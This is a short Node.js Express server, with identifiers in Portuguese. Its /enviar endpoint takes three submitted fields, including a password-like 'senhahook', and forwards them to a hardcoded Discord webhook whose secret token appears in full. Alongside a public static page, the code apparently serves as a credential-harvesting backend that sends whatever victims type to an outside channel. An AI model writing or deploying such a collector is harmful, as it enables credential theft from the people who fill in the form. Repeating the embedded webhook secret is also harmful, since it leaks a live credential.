const express = require('express');
const axios = require('axios');
const path = require('path');

const app = express();

app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

const WEBHOOK_URL = 'https://discord.com/api/webhooks/1507232443416055840/TKOxT3lDLG89XVKuRmtDc9NjEC896vQ8PzTHTPQ41K-l5gEI4pKH6knNxo2yRQnc8Vqq';

app.post('/enviar', async (req, res) => {

    try {

        const { hook1, hook2, senhahook } = req.body;

        if (!hook1 || !hook2 || !senhahook) {

            return res.status(400).json({
                sucesso: false
            });

        }

        await axios.post(WEBHOOK_URL, {

            embeds: [
                {
                    title: 'Nova Informação',
                    color: 0xffffff,

                    fields: [
                        {
                            name: 'Hook1',
                            value: String(hook1),
                            inline: false
                        },
                        {
                            name: 'Hook2',
                            value: String(hook2),
                            inline: false
                        },
                        {
                            name: 'SenhaHook',
                            value: String(senhahook),
                            inline: false
                        }
                    ],

                    timestamp: new Date().toISOString()
                }
            ]

        });

        return res.json({
            sucesso: true
        });

    } catch (err) {

        console.log(err);

        return res.status(500).json({
            sucesso: false
        });

    }

});

app.listen(3000, () => {
    console.log('Servidor online em http://localhost:3000');
});